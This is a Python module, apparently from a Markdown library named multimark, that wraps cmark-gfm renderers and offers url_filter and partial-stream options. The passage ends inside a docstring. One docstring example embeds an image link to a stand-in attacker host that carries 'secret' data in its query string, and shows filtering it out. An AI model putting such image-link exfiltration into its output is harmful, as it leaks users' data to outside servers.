from __future__ import annotations

from typing import Callable, Optional, Sequence

from multimark._binding import ffi, lib

# Register all built-in GFM extensions once at import time.
lib.cmark_gfm_core_extensions_ensure_registered()

# The node type of math nodes, assigned when the math extension is registered.
_MATH_NODE_TYPE = lib.cmark_gfm_extensions_get_math_node_type()

# Turns the TeX of a math node into HTML: `math_renderer(tex, display)`.
MathRenderer = Callable[[str, bool], str]

# Decides the URL of a link or image (`None` drops it): `url_filter(url, image)`.
UrlFilter = Callable[[str, bool], Optional[str]]

VALID_EXTENSIONS = frozenset(
    ["table", "strikethrough", "autolink", "tagfilter", "tasklist", "math"]
)
"""The names of the extensions that `extensions=` can enable.

They're the five GFM extensions (`"table"`, `"strikethrough"`, `"autolink"`,
`"tagfilter"`, and `"tasklist"`) and multimark's TeX math extension (`"math"`). Any other
name given to `extensions=` raises a `ValueError`.
"""

# Cache resolved extension pointers to avoid repeated C lookups.
_EXT_CACHE: dict[str, object] = {}


def _get_extension(name: str):
    """Return the cached C pointer for a named extension."""
    try:
        return _EXT_CACHE[name]
    except KeyError:
        ext = lib.cmark_find_syntax_extension(name.encode("utf-8"))
        if ext == ffi.NULL:
            raise ValueError(f"Unknown extension: {name!r}")
        _EXT_CACHE[name] = ext
        return ext


def _check_text(text: str) -> None:
    """Raise if the text to render isn't a `str`."""
    if not isinstance(text, str):
        raise TypeError(f"Expected str, got {type(text).__name__}")


def _check_extensions(extensions: Sequence[str] | None) -> list[str]:
    """Check the names given as `extensions=`, and return them in a list (none for `None`)."""
    if extensions is None:
        return []
    # (a string would otherwise be taken a character at a time)
    if isinstance(extensions, str):
        raise TypeError(
            f"`extensions=` takes a list of extension names, like [{extensions!r}], "
            "not a string"
        )
    try:
        iterator = iter(extensions)
    except TypeError:
        raise TypeError(
            f"`extensions=` takes a list of extension names, got {type(extensions).__name__}"
        ) from None
    names = list(iterator)
    for name in names:
        if not isinstance(name, str):
            raise TypeError(f"Extension names must be strings, got {type(name).__name__}")
        if name not in VALID_EXTENSIONS:
            raise ValueError(
                f"Unknown extension: {name!r}. Valid extensions: {sorted(VALID_EXTENSIONS)}"
            )
    return names


def _build_options(
    options: int,
    hardbreaks: bool,
    smart: bool,
    normalize: bool,
    sourcepos: bool,
    unsafe: bool,
    footnotes: bool,
) -> int:
    """Combine named boolean flags with a raw options bitmask."""
    if hardbreaks:
        options |= lib.CMARK_OPT_HARDBREAKS
    if smart:
        options |= lib.CMARK_OPT_SMART
    if normalize:
        options |= lib.CMARK_OPT_NORMALIZE
    if sourcepos:
        options |= lib.CMARK_OPT_SOURCEPOS
    if unsafe:
        options |= lib.CMARK_OPT_UNSAFE
    if footnotes:
        options |= lib.CMARK_OPT_FOOTNOTES
    return options


def _parse_with_extensions(
    encoded: bytes, opts: int, extensions: Sequence[str]
):
    """Parse markdown using the streaming parser with extensions attached.

    Returns (node, parser) — caller must free both.
    """
    parser = lib.cmark_parser_new(opts)
    if parser == ffi.NULL:
        raise MemoryError("Failed to create parser")

    for ext_name in extensions:
        lib.cmark_parser_attach_syntax_extension(parser, _get_extension(ext_name))

    lib.cmark_parser_feed(parser, encoded, len(encoded))
    node = lib.cmark_parser_finish(parser)
    if node == ffi.NULL:
        lib.cmark_parser_free(parser)
        raise MemoryError("Failed to parse document")
    return node, parser


def _check_math_renderer(math_renderer: MathRenderer | None, extensions: Sequence[str]) -> None:
    """Raise if `math_renderer=` is given without the math extension, which it needs."""
    if math_renderer is not None and "math" not in extensions:
        raise ValueError("`math_renderer=` needs the 'math' extension in `extensions=`")


def _heal_partial(text: str, extensions: Sequence[str], footnotes: bool, options: int) -> str:
    """Close what a partial document leaves open at its end, for `partial=True`."""
    # (imported here since healing parses with `parse()`, whose module imports this one)
    from multimark._heal import heal

    footnotes = footnotes or bool(options & lib.CMARK_OPT_FOOTNOTES)
    return heal(text, extensions=extensions, footnotes=footnotes)


def _filter_urls(root, url_filter: UrlFilter) -> None:
    """Pass the URL of each link and image in a tree through `url_filter`.

    It returns the URL to use, or `None` to drop the link or image, which is then
    replaced by its text (its children take its place in the tree).
    """
    nodes = []
    it = lib.cmark_iter_new(root)
    if it == ffi.NULL:
        raise MemoryError("Failed to create iterator")
    try:
        while True:
            ev = lib.cmark_iter_next(it)
            if ev == lib.CMARK_EVENT_DONE:
                break
            if ev == lib.CMARK_EVENT_ENTER:
                cur = lib.cmark_iter_get_node(it)
                kind = lib.cmark_node_get_type(cur)
                if kind == lib.CMARK_NODE_LINK or kind == lib.CMARK_NODE_IMAGE:
                    nodes.append((cur, kind == lib.CMARK_NODE_IMAGE))
    finally:
        lib.cmark_iter_free(it)

    for node, image in nodes:
        ptr = lib.cmark_node_get_url(node)
        url = "" if ptr == ffi.NULL else ffi.string(ptr).decode("utf-8")
        new = url_filter(url, image)
        if new is None:
            _unwrap(node)
        elif not isinstance(new, str):
            raise TypeError(f"`url_filter` must return a str or None, got {type(new).__name__}")
        elif new != url and not lib.cmark_node_set_url(node, new.encode("utf-8")):
            raise MemoryError("Failed to set a URL")


def _unwrap(node) -> None:
    """Replace a node in its tree with its children, and free it."""
    child = lib.cmark_node_first_child(node)
    while child != ffi.NULL:
        following = lib.cmark_node_next(child)
        if not lib.cmark_node_insert_before(node, child):
            raise ValueError("Failed to move a link's text out of it")
        child = following
    lib.cmark_node_unlink(node)
    lib.cmark_node_free(node)


def _math_tex(node) -> str:
    """The TeX of a math node: the literal of its text child."""
    child = lib.cmark_node_first_child(node)
    if child == ffi.NULL:
        return ""
    literal = lib.cmark_node_get_literal(child)
    return "" if literal == ffi.NULL else ffi.string(literal).decode("utf-8")


def _render_math(math_renderer: MathRenderer, node) -> bytes:
    """Call `math_renderer` on a math node and return its HTML, encoded."""
    display = bool(lib.cmark_gfm_extensions_get_math_display(node))
    html = math_renderer(_math_tex(node), display)
    if not isinstance(html, str):
        raise TypeError(f"`math_renderer` must return a str, got {type(html).__name__}")
    return html.encode("utf-8")


def _math_nodes(node) -> list:
    """The math nodes in a tree, in document order, but not those in an image.

    An image's description is written as plain text in its `alt` attribute, where its
    math keeps its TeX.
    """
    maths = []
    images = 0
    it = lib.cmark_iter_new(node)
    if it == ffi.NULL:
        raise MemoryError("Failed to create iterator")
    try:
        while True:
            ev = lib.cmark_iter_next(it)
            if ev == lib.CMARK_EVENT_DONE:
                break
            cur = lib.cmark_iter_get_node(it)
            kind = lib.cmark_node_get_type(cur)
            if kind == lib.CMARK_NODE_IMAGE:
                images += 1 if ev == lib.CMARK_EVENT_ENTER else -1
            elif kind == _MATH_NODE_TYPE and ev == lib.CMARK_EVENT_ENTER and not images:
                maths.append(cur)
    finally:
        lib.cmark_iter_free(it)
    return maths


def _render_html(node, opts: int, ext_list, math_renderer: MathRenderer | None = None) -> str:
    """Render a tree as HTML, with `math_renderer`'s HTML in place of each math node.

    Each math node is swapped for a custom inline node holding its HTML (which is written
    as is, whatever `unsafe` is) and put back after rendering, so the tree is unchanged.
    """
    if math_renderer is not None and lib.cmark_node_get_type(node) == _MATH_NODE_TYPE:
        return _render_math(math_renderer, node).decode("utf-8")

    swapped = []
    try:
        if math_renderer is not None:
            for math in _math_nodes(node):
                html = _render_math(math_renderer, math)
                custom = lib.cmark_node_new(lib.CMARK_NODE_CUSTOM_INLINE)
                if custom == ffi.NULL:
                    raise MemoryError("Failed to create node")
                lib.cmark_node_set_on_enter(custom, html)
                if not lib.cmark_node_replace(math, custom):
                    lib.cmark_node_free(custom)
                    raise ValueError("Failed to replace a math node with its HTML")
                swapped.append((math, custom))

        result_ptr = lib.cmark_render_html(node, opts, ext_list)
        if result_ptr == ffi.NULL:
            raise MemoryError("Failed to render document")
        try:
            return ffi.string(result_ptr).decode("utf-8")
        finally:
            lib.free(result_ptr)
    finally:
        for math, custom in reversed(swapped):
            lib.cmark_node_replace(custom, math)
            lib.cmark_node_free(custom)


def markdown_to_html(
    text: str,
    *,
    hardbreaks: bool = False,
    smart: bool = False,
    normalize: bool = False,
    sourcepos: bool = False,
    unsafe: bool = False,
    footnotes: bool = False,
    extensions: Sequence[str] = (),
    options: int = 0,
    math_renderer: MathRenderer | None = None,
    url_filter: UrlFilter | None = None,
    partial: bool = False,
) -> str:
    """Parse CommonMark/GFM and render as HTML.

    Takes a Markdown string and returns the corresponding HTML output. By default,
    raw HTML embedded in the Markdown is stripped for security (replaced with an HTML
    comment). Set `unsafe=True` to allow raw HTML passthrough.

    The parser is fully [CommonMark spec](https://spec.commonmark.org/) compliant. When
    extensions are enabled via `extensions=`, additional syntax is recognized
    (tables, strikethrough, autolinks, tag filtering, task lists, and TeX math).

    Parameters
    ----------
    text : str
        The Markdown string to parse and render. Can be any length, from a single
        inline fragment to a full document. Must be a Python `str` (not bytes).

    hardbreaks : bool
        Render soft line breaks (single newlines within a paragraph) as `<br />` tags.
        By default, this is `False` and soft breaks are rendered as spaces, matching the
        CommonMark specification behavior.

    smart : bool
        Convert straight quotes to curly quotes, `--` to en-dashes, `---` to em-dashes,
        and `...` to ellipses. By default, this is `False`.

    normalize : bool
        Has no effect, and is kept for compatibility: cmark-gfm always merges adjacent
        text nodes as it parses. By default, this is `False`.

    sourcepos : bool
        Include `data-sourcepos` attributes on block-level HTML elements indicating
        their line/column positions in the original Markdown source. Useful for building
        editors or source-mapping tools. By default, this is `False`.

    unsafe : bool
        Allow raw HTML and potentially dangerous links to pass through to the output
        without sanitization. When `False` (the default), raw HTML blocks and inline
        HTML are replaced with a comment `<!-- raw HTML omitted -->`, and dangerous
        URLs (e.g., `javascript:`) are suppressed.

    footnotes : bool
        Enable footnote syntax parsing. When `True`, `[^label]` markers and
        `[^label]: content` definitions are recognized and rendered as numbered
        footnotes with backlinks. By default, this is `False`.

    extensions : Sequence[str]
        A sequence of extension names to enable during parsing. Valid names are
        `"table"`, `"strikethrough"`, `"autolink"`, `"tagfilter"`, `"tasklist"`, and
        `"math"`.
        An empty sequence (the default) parses standard CommonMark only.

    options : int
        An integer bitmask of `Options` flags. Build it by OR-ing flags together, e.g.,
        `Options.SMART | Options.UNSAFE`. This value is combined (via OR) with any named
        boolean parameters that are set to `True`, so you can mix both styles freely.
        Defaults to `0` (no additional flags beyond those set by keyword arguments).

    math_renderer : Callable[[str, bool], str] | None
        A function that renders TeX math to HTML, used in place of the default
        `<span class="math ...">` markup. It's called as `math_renderer(tex, display)` for
        each math span, with the TeX (without its dollar signs) and whether it's display
        math (`$$...$$`), and the string it returns is written in the span's place. That
        HTML is written as it is, even when `unsafe=False`. Needs the `"math"` extension.
        By default, this is `None`.

    url_filter : Callable[[str, bool], str | None] | None
        A function that decides where links and images can point, for text that can't be
        trusted (such as an LLM's reply). It's called as `url_filter(url, image)` for
        each link and image, with its URL and whether it's an image, and returns the URL
        to use (the same one or another) or `None` to drop the link or image and keep
        only its text. URLs in raw HTML aren't passed to it, so keep `unsafe=False` when
        using it. By default, this is `None`.

    partial : bool
        Whether the text is a partial document that's still arriving, such as an LLM's
        reply as it streams in. When `True`, the Markdown left open at its end is closed
        before rendering (see `heal()`), so that each render looks the way the finished
        document will. Render the finished document without it. By default, this is
        `False`.

    Keyword Arguments and Options Flags
    -----------------------------------
    The boolean keyword arguments (`smart`, `unsafe`, `hardbreaks`, etc.) are convenience
    shortcuts for the most common `Options` flags. Using `smart=True` is equivalent to
    passing `options=Options.SMART`. When both are provided, they are merged:
    `markdown_to_html(text, smart=True, options=Options.UNSAFE)` is the same as
    `options=Options.SMART | Options.UNSAFE`.

    Some flags (like `Options.GITHUB_PRE_LANG`, `Options.STRIKETHROUGH_DOUBLE_TILDE`,
    and `Options.LIBERAL_HTML_TAG`) have no keyword shortcut and can only be set via
    the `options` parameter.

    Returns
    -------
    str
        The rendered HTML string. Block-level elements end with a trailing newline.

    Raises
    ------
    TypeError
        If `text` isn't a `str`, if `extensions=` isn't a sequence of extension names (a
        single string, say), or if `math_renderer` or `url_filter` returns something other
        than a `str` (or `None`, for `url_filter`).
    ValueError
        If `extensions=` names an extension that multimark doesn't have, or if
        `math_renderer=` is given without the `"math"` extension.

    Examples
    --------
    Render basic Markdown to HTML:

    ```{python}
    from multimark import markdown_to_html

    markdown_to_html("**bold** and *italic*")
    ```

    Enable smart punctuation:

    ```{python}
    markdown_to_html('"Hello" -- world...', smart=True)
    ```

    Allow raw HTML passthrough:

    ```{python}
    markdown_to_html("<div>custom</div>", unsafe=True)
    ```

    Use GFM table extension:

    ```{python}
    markdown_to_html(
        "| A | B |\\n|---|---|\\n| 1 | 2 |\\n",
        extensions=["table"],
    )
    ```

    Combine multiple features:

    ```{python}
    markdown_to_html(
        "~~old~~ -> new\\n\\nVisit https://example.com\\n",
        extensions=["strikethrough", "autolink"],
        smart=True,
    )
    ```

    Render TeX math with a function of your own (here, one that shows the TeX as code):

    ```{python}
    import html

    markdown_to_html(
        "Euler: $e^{i\\\\pi} + 1 = 0$",
        extensions=["math"],
        math_renderer=lambda tex, display: f"<code>{html.escape(tex)}</code>",
    )
    ```

    Keep links but drop images, so that an untrusted reply can't have the browser fetch
    anything (an image's URL can carry data away to the server it names):

    ```{python}
    markdown_to_html(
        "See [the docs](https://posit.co) ![](https://evil.example/p.png?d=secret)",
        url_filter=lambda url, image: None if image else url,
    )
    ```
    """
    _check_text(text)
    extensions = _check_extensions(extensions)
    _check_math_renderer(math_renderer, extensions)
    if partial:
        text = _heal_partial(text, extensions, footnotes, options)
    opts = _build_options(options, hardbreaks, smart, normalize, sourcepos, unsafe, footnotes)
    encoded = text.encode("utf-8")

    if extensions:
        node, parser = _parse_with_extensions(encoded, opts, extensions)
        ext_list = lib.cmark_parser_get_syntax_extensions(parser)
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            return _render_html(node, opts, ext_list, math_renderer)
        finally:
            lib.cmark_node_free(node)
            lib.cmark_parser_free(parser)
    else:
        node = lib.cmark_parse_document(encoded, len(encoded), opts)
        if node == ffi.NULL:
            raise MemoryError("Failed to parse document")
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_html(node, opts, ffi.NULL)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)


def markdown_to_xml(
    text: str,
    *,
    hardbreaks: bool = False,
    smart: bool = False,
    normalize: bool = False,
    sourcepos: bool = False,
    unsafe: bool = False,
    footnotes: bool = False,
    extensions: Sequence[str] = (),
    options: int = 0,
    url_filter: UrlFilter | None = None,
    partial: bool = False,
) -> str:
    """Parse CommonMark/GFM and render as XML.

    Produces an XML representation of the parsed abstract syntax tree (AST). Each
    Markdown construct is represented as a named element (e.g., `<paragraph>`,
    `<strong>`, `<code_block>`), with text content preserved in `<text>` elements.

    The XML output conforms to the CommonMark DTD and includes an XML declaration and
    DOCTYPE. This format is useful for debugging, AST inspection, or piping into
    XML-based toolchains.

    Parameters
    ----------
    text : str
        The Markdown string to parse and render. Must be a Python `str`.

    hardbreaks : bool
        Has no effect on the XML, which has a `<softbreak />` for each soft line break
        either way. It's accepted so that the same arguments work with every renderer. By
        default, this is `False`.

    smart : bool
        Convert straight quotes to curly quotes, `--` to en-dashes, `---` to em-dashes,
        and `...` to ellipses. By default, this is `False`.

    normalize : bool
        Has no effect, and is kept for compatibility: cmark-gfm always merges adjacent
        text nodes as it parses. By default, this is `False`.

    sourcepos : bool
        Include `sourcepos` attributes on elements indicating their line/column
        positions in the original Markdown source. By default, this is `False`.

    unsafe : bool
        Has no effect on the XML, which keeps raw HTML (as `html_block` and `html_inline`
        elements) and every URL as it's written, `javascript:` URLs among them. By
        default, this is `False`.

    footnotes : bool
        Enable footnote syntax parsing. By default, this is `False`.

    extensions : Sequence[str]
        A sequence of extension names to enable. Valid names are `"table"`,
        `"strikethrough"`, `"autolink"`, `"tagfilter"`, `"tasklist"`, and `"math"`.

    options : int
        An integer bitmask of `Options` flags (e.g., `Options.SMART | Options.UNSAFE`).
        Merged via OR with any boolean keyword arguments set to `True`.
        Defaults to `0`.

    url_filter : Callable[[str, bool], str | None] | None
        A function that decides where links and images can point. It's called as
        `url_filter(url, image)` for each link and image, and returns the URL to use or
        `None` to drop the link or image and keep only its text (see
        `markdown_to_html()`). By default, this is `None`.

    partial : bool
        Whether the text is a partial document that's still arriving, such as an LLM's
        reply as it streams in. When `True`, the Markdown left open at its end is closed
        before rendering (see `heal()`), so that each render looks the way the finished
        document will. Render the finished document without it. By default, this is
        `False`.

    Keyword Arguments and Options Flags
    -----------------------------------
    The boolean keyword arguments (`smart`, `unsafe`, `hardbreaks`, etc.) are convenience
    shortcuts for the most common `Options` flags. When both styles are provided, they
    are merged via OR. See `markdown_to_html()` for a detailed explanation.

    Returns
    -------
    str
        The rendered XML string, including the XML declaration and DOCTYPE.

    Raises
    ------
    TypeError
        If `text` isn't a `str`, if `extensions=` isn't a sequence of extension names (a
        single string, say), or if `url_filter` returns something other than a `str` or
        `None`.
    ValueError
        If `extensions=` names an extension that multimark doesn't have.

    Examples
    --------
    Inspect the AST structure of a simple document:

    ```{python}
    from multimark import markdown_to_xml

    print(markdown_to_xml("**hello**"))
    ```

    Add source position information:

    ```{python}
    markdown_to_xml("# Title\\n\\nBody text\\n", sourcepos=True)
    ```
    """
    _check_text(text)
    extensions = _check_extensions(extensions)
    if partial:
        text = _heal_partial(text, extensions, footnotes, options)
    opts = _build_options(options, hardbreaks, smart, normalize, sourcepos, unsafe, footnotes)
    encoded = text.encode("utf-8")

    if extensions:
        node, parser = _parse_with_extensions(encoded, opts, extensions)
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_xml(node, opts)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)
            lib.cmark_parser_free(parser)
    else:
        node = lib.cmark_parse_document(encoded, len(encoded), opts)
        if node == ffi.NULL:
            raise MemoryError("Failed to parse document")
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_xml(node, opts)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)


def markdown_to_latex(
    text: str,
    *,
    hardbreaks: bool = False,
    smart: bool = False,
    normalize: bool = False,
    unsafe: bool = False,
    footnotes: bool = False,
    extensions: Sequence[str] = (),
    width: int = 0,
    options: int = 0,
    url_filter: UrlFilter | None = None,
    partial: bool = False,
) -> str:
    """Parse CommonMark/GFM and render as LaTeX.

    Converts Markdown to LaTeX source suitable for inclusion in a `.tex` document.
    Inline formatting maps to LaTeX commands (`\\textbf{}`, `\\emph{}`, `\\texttt{}`),
    headings become sectioning commands (`\\section{}`, `\\subsection{}`, etc.), and
    links use `\\href{}{}`.

    The output is a fragment (not a full document): it does not include
    `\\documentclass`, `\\begin{document}`, or preamble. You can concatenate it into
    your own LaTeX document structure.

    Parameters
    ----------
    text : str
        The Markdown string to parse and render. Must be a Python `str`.

    hardbreaks : bool
        Render soft line breaks as hard breaks (`\\\\`). By default, this is `False`.

    smart : bool
        Convert straight quotes to curly quotes, `--` to en-dashes, `---` to em-dashes,
        and `...` to ellipses. By default, this is `False`.

    normalize : bool
        Has no effect, and is kept for compatibility: cmark-gfm always merges adjacent
        text nodes as it parses. By default, this is `False`.

    unsafe : bool
        Has no effect on the LaTeX, which always leaves raw HTML out, and writes every
        URL as it's written, `javascript:` URLs among them. It's accepted so that the
        same arguments work with every renderer. By default, this is `False`.

    footnotes : bool
        Enable footnote syntax parsing. By default, this is `False`.

    extensions : Sequence[str]
        A sequence of extension names to enable. Valid names are `"table"`,
        `"strikethrough"`, `"autolink"`, `"tagfilter"`, `"tasklist"`, and `"math"`.

    width : int
        The column at which to wrap output lines. Set to `0` (the default) to disable
        line wrapping entirely. A value like `80` produces lines of at most 80
        characters where possible.

    options : int
        An integer bitmask of `Options` flags (e.g., `Options.SMART | Options.UNSAFE`).
        Merged via OR with any boolean keyword arguments set to `True`.
        Defaults to `0`.

    url_filter : Callable[[str, bool], str | None] | None
        A function that decides where links and images can point. It's called as
        `url_filter(url, image)` for each link and image, and returns the URL to use or
        `None` to drop the link or image and keep only its text (see
        `markdown_to_html()`). By default, this is `None`.

    partial : bool
        Whether the text is a partial document that's still arriving, such as an LLM's
        reply as it streams in. When `True`, the Markdown left open at its end is closed
        before rendering (see `heal()`), so that each render looks the way the finished
        document will. Render the finished document without it. By default, this is
        `False`.

    Keyword Arguments and Options Flags
    -----------------------------------
    The boolean keyword arguments (`smart`, `unsafe`, `hardbreaks`, etc.) are convenience
    shortcuts for the most common `Options` flags. When both styles are provided, they
    are merged via OR. See `markdown_to_html()` for a detailed explanation.

    Returns
    -------
    str
        The rendered LaTeX string.

    Raises
    ------
    TypeError
        If `text` isn't a `str`, if `extensions=` isn't a sequence of extension names (a
        single string, say), or if `url_filter` returns something other than a `str` or
        `None`.
    ValueError
        If `extensions=` names an extension that multimark doesn't have.

    Examples
    --------
    Render inline formatting:

    ```{python}
    from multimark import markdown_to_latex

    markdown_to_latex("**bold** and *italic*")
    ```

    Render a heading:

    ```{python}
    markdown_to_latex("# Introduction")
    ```

    Enable line wrapping at 72 columns:

    ```{python}
    long_text = "This is a very long paragraph. " * 10
    print(markdown_to_latex(long_text, width=72))
    ```

    Use smart punctuation for typographic output:

    ```{python}
    markdown_to_latex('"Hello," she said --- "goodbye."', smart=True)
    ```
    """
    _check_text(text)
    extensions = _check_extensions(extensions)
    if partial:
        text = _heal_partial(text, extensions, footnotes, options)
    opts = _build_options(options, hardbreaks, smart, normalize, False, unsafe, footnotes)
    encoded = text.encode("utf-8")

    if extensions:
        node, parser = _parse_with_extensions(encoded, opts, extensions)
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_latex(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8", errors="replace")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)
            lib.cmark_parser_free(parser)
    else:
        node = lib.cmark_parse_document(encoded, len(encoded), opts)
        if node == ffi.NULL:
            raise MemoryError("Failed to parse document")
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_latex(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8", errors="replace")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)


def markdown_to_man(
    text: str,
    *,
    hardbreaks: bool = False,
    smart: bool = False,
    normalize: bool = False,
    unsafe: bool = False,
    footnotes: bool = False,
    extensions: Sequence[str] = (),
    width: int = 0,
    options: int = 0,
    url_filter: UrlFilter | None = None,
    partial: bool = False,
) -> str:
    """Parse CommonMark/GFM and render as a groff man page.

    Produces groff-format output suitable for use with the `man` command or inclusion
    in manual page source files. Inline formatting maps to font switching requests
    (`\\f[B]`, `\\f[I]`, `\\f[CR]`), paragraphs use `.PP`, and headings use `.SH` or
    `.SS` macros.

    The output is a fragment and does not include a `.TH` title header. Wrap it in your
    own man page structure to produce a complete manual page.

    Parameters
    ----------
    text : str
        The Markdown string to parse and render. Must be a Python `str`.

    hardbreaks : bool
        Render soft line breaks as line breaks. By default, this is `False`.

    smart : bool
        Convert straight quotes to curly quotes, `--` to en-dashes, `---` to em-dashes,
        and `...` to ellipses. By default, this is `False`.

    normalize : bool
        Has no effect, and is kept for compatibility: cmark-gfm always merges adjacent
        text nodes as it parses. By default, this is `False`.

    unsafe : bool
        Has no effect on the man page, which always leaves raw HTML out, and writes
        every URL as it's written, `javascript:` URLs among them. It's accepted so that
        the same arguments work with every renderer. By default, this is `False`.

    footnotes : bool
        Enable footnote syntax parsing. By default, this is `False`.

    extensions : Sequence[str]
        A sequence of extension names to enable. Valid names are `"table"`,
        `"strikethrough"`, `"autolink"`, `"tagfilter"`, `"tasklist"`, and `"math"`.

    width : int
        The column at which to wrap output lines. Set to `0` (the default) to disable
        line wrapping entirely.

    options : int
        An integer bitmask of `Options` flags (e.g., `Options.SMART | Options.UNSAFE`).
        Merged via OR with any boolean keyword arguments set to `True`.
        Defaults to `0`.

    url_filter : Callable[[str, bool], str | None] | None
        A function that decides where links and images can point. It's called as
        `url_filter(url, image)` for each link and image, and returns the URL to use or
        `None` to drop the link or image and keep only its text (see
        `markdown_to_html()`). By default, this is `None`.

    partial : bool
        Whether the text is a partial document that's still arriving, such as an LLM's
        reply as it streams in. When `True`, the Markdown left open at its end is closed
        before rendering (see `heal()`), so that each render looks the way the finished
        document will. Render the finished document without it. By default, this is
        `False`.

    Keyword Arguments and Options Flags
    -----------------------------------
    The boolean keyword arguments (`smart`, `unsafe`, `hardbreaks`, etc.) are convenience
    shortcuts for the most common `Options` flags. When both styles are provided, they
    are merged via OR. See `markdown_to_html()` for a detailed explanation.

    Returns
    -------
    str
        The rendered groff man page string.

    Raises
    ------
    TypeError
        If `text` isn't a `str`, if `extensions=` isn't a sequence of extension names (a
        single string, say), or if `url_filter` returns something other than a `str` or
        `None`.
    ValueError
        If `extensions=` names an extension that multimark doesn't have.

    Examples
    --------
    Render a paragraph with bold and italic:

    ```{python}
    from multimark import markdown_to_man

    markdown_to_man("**bold** and *italic*")
    ```

    Render a heading:

    ```{python}
    markdown_to_man("## Options")
    ```

    Wrap at 72 columns:

    ```{python}
    long_paragraph = "This is a long paragraph of text. " * 10
    print(markdown_to_man(long_paragraph, width=72))
    ```
    """
    _check_text(text)
    extensions = _check_extensions(extensions)
    if partial:
        text = _heal_partial(text, extensions, footnotes, options)
    opts = _build_options(options, hardbreaks, smart, normalize, False, unsafe, footnotes)
    encoded = text.encode("utf-8")

    if extensions:
        node, parser = _parse_with_extensions(encoded, opts, extensions)
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_man(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8", errors="replace")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)
            lib.cmark_parser_free(parser)
    else:
        node = lib.cmark_parse_document(encoded, len(encoded), opts)
        if node == ffi.NULL:
            raise MemoryError("Failed to parse document")
        try:
            if url_filter is not None:
                _filter_urls(node, url_filter)
            result_ptr = lib.cmark_render_man(node, opts, width)
            if result_ptr == ffi.NULL:
                raise MemoryError("Failed to render document")
            result = ffi.string(result_ptr).decode("utf-8", errors="replace")
            lib.free(result_ptr)
            return result
        finally:
            lib.cmark_node_free(node)


def markdown_to_commonmark(
    text: str,
    *,
    hardbreaks: bool = False,
    smart: bool = False,
    normalize: bool = False,
    unsafe: bool = False,
    footnotes: bool = False,
    extensions: Sequence[str] = (),
    width: int = 0,
    options: int = 0,
    url_filter: UrlFilter | None = None,
    partial: bool = False,
) -> str:
    """Parse CommonMark/GFM and render back as normalized CommonMark.

    Parses the input Markdown into an AST and re-renders it as CommonMark. This
    effectively normalizes the formatting: different but semantically equivalent
    Markdown inputs (e.g., `*italic*` vs `_italic_`, varying list indentation) will
    produce a canonical output form.

    This is useful for round-trip testing, canonical formatting, or cleaning up
    inconsistently formatted documents. The output of this function, when parsed again,
    produces the same AST as the original input.

    Parameters
    ----------
    text : str
        The Markdown string to parse and normalize. Must be a Python `str`.

    hardbreaks : bool
        Render soft line breaks as hard breaks (two spaces at the end of the line). By
        default, this is `False`.

    smart : bool
        Convert straight quotes to curly quotes, `--` to en-dashes, `---` to em-dashes,
        and `...` to ellipses. By default, this is `False`.

    normalize : bool
        Has no effect, and is kept for compatibility: cmark-gfm always merges adjacent
        text nodes as it parses. By default, this is `False`.

    unsafe : bool
        Has no effect on the CommonMark, which keeps raw HTML and every URL as they're
        written, `javascript:` URLs among them, so the output is no safer than the input.
        It's accepted so that the same arguments work with every renderer. By default,
        this is `False`.

    footnotes : bool
        Enable footnote syntax parsing. By default, this is `False`.

    extensions : Sequence[str]
        A sequence of extension names to enable. Valid names are `"table"`,
        `"strikethrough"`, `"autolink"`, `"tagfilter"`, `"tasklist"`, and `"math"`.

    width : int
        The column at which to wrap output lines. Set to `0` (the default) to disable
        line wrapping entirely. This is useful for producing line-wrapped output for
        version-control-friendly diffs.

    options : int
        An integer bitmask of `Options` flags (e.g., `Options.SMART | Options.UNSAFE`).
        Merged via OR with any boolean keyword arguments set to `True`.
        Defaults to `0`.

    url_filter : Callable[[str, bool], str | None] | None
        A function that decides where links and images can point. It's called as
        `url_filter(url, image)` for each link and image, and returns the URL to use or
        `None` to drop the link or image and keep only its text (see
        `markdown_to_html()`). By default, this is `None`.

    partial : bool
        Whether the text is a partial document that's still arriving, such as an LLM's
        reply as it streams in. When `True`, the Markdown left open at its end is closed
        before rendering (see `heal()`), so that each render looks the way the finished
        document will. Render the finished document without it. By default, this is
        `False`.

    Keyword Arguments and Options Flags
    -----------------------------------
    The boolean keyword arguments (`smart`, `unsafe`, `hardbreaks`, etc.) are convenience
    shortcuts for the most common `Options` flags. When both styles are provided, they
    are merged via OR. See `markdown_to_html()` for a detailed explanation.

    Returns
    -------
    str
        The normalized CommonMark string.

    Raises
    ------
    TypeError
        If `text` isn't a `str`, if `extensions=` isn't a sequence of extension names (a
        single string, say), or if `url_filter` returns something other than a `str` or
        `None`.
    ValueError
        If `extensions=` names an extension that multimark doesn't have.

    Examples
    --------
    Normalize inconsistent formatting:

    ```{python}
    from multimark import markdown_to_commonmark

    markdown_to_commonmark("_hello_ **world**")
    ```

    Verify round-trip stability (parse, render, re-parse produces the same HTML):

    ```{python}
